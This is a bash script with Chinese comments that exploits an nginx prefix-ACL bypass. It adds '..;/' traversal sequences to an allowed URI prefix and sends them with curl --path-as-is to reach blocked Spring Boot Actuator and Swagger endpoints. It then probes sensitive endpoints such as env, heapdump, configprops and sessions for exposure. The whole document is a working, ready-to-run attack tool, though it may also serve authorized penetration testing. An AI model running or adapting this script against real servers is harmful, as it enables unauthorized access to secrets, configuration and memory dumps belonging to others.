#!/usr/bin/env bash
# nginx 原始 URI 前缀 ACL 绕过 -> Spring Boot Actuator / Swagger 静态面
# 用法: bash nginx_prefix_acl_bypass.sh https://host/ /api/v1/v/
#   第 2 个参数是 nginx 放行的原始前缀（含首尾斜杠，前缀有几段就穿几层）
set -u
H="${1:?usage: $0 https://host/ /api/v1/v/}"
PFX="${2:-/api/v1/v/}"

# 计算穿越串: 前缀段数 n -> "..;/" * n 再加 "../"
n=$(echo "$PFX" | tr -cd '/' | wc -c)      # 前导 '/' + 每段后的 '/' => 段数
n=$((n-1))
TRAV=""
for i in $(seq 1 "$n"); do TRAV="${TRAV}..\\;/"; done
TRAV="${TRAV}../"
ROOT="${H%/}${PFX}${TRAV}"                 # 例: https://h/api/v1/v/..;/..;/../
echo "[*] prefix=$PFX segs=$n trav=$TRAV"
echo "[*] root=$ROOT"

C="curl -sk --noproxy * --path-as-is --max-time 15"

echo
echo "=== 0) 基线：直连管理面（期望 000 连接重置 = 存在前缀 ACL） ==="
$C -o /dev/null -w '  /actuator/health -> %{http_code}\n' "${H%/}/actuator/health"

echo
echo "=== 1) 穿越命中 actuator ==="
$C -i "${ROOT}actuator/health" | sed -n '1,12p'

echo
echo "=== 2) 端点清单 ==="
$C "${ROOT}actuator"

echo
echo "=== 3) 静态面 ==="
for p in swagger-ui.html swagger-resources v2/api-docs v3/api-docs \
         webjars/springfox-swagger-ui/springfox.js; do
  printf '  %-45s ' "$p"
  $C -o /dev/null -w '%{http_code} %{size_download}\n' "${ROOT}${p}"
done

echo
echo "=== 4) 敏感端点逐个排查（200 才算暴露） ==="
for ep in env configprops heapdump mappings beans loggers metrics prometheus \
          sessions threaddump scheduledtasks caches refresh; do
  printf '  %-16s ' "$ep"
  $C -o /dev/null -w '%{http_code} %{size_download}\n' "${ROOT}actuator/${ep}"
done

echo
echo "=== 5) 404 兜底证伪：不存在的路径 vs 真实无 token 端点，比对 sha256 ==="
a=$($C "${ROOT}zzz_no_such_8811" | sha256sum | cut -c1-16)
b=$($C "${ROOT}actuator/info"    | sha256sum | cut -c1-16)
echo "  fake=${a}  info=${b}  (相同 => 401 body 是全局 404 兜底，不代表鉴权拦截)"

echo
echo "[*] 换前缀/换主机: 对同族其它前缀重跑本脚本（如 /api/v1/f/ 对应文件服务）"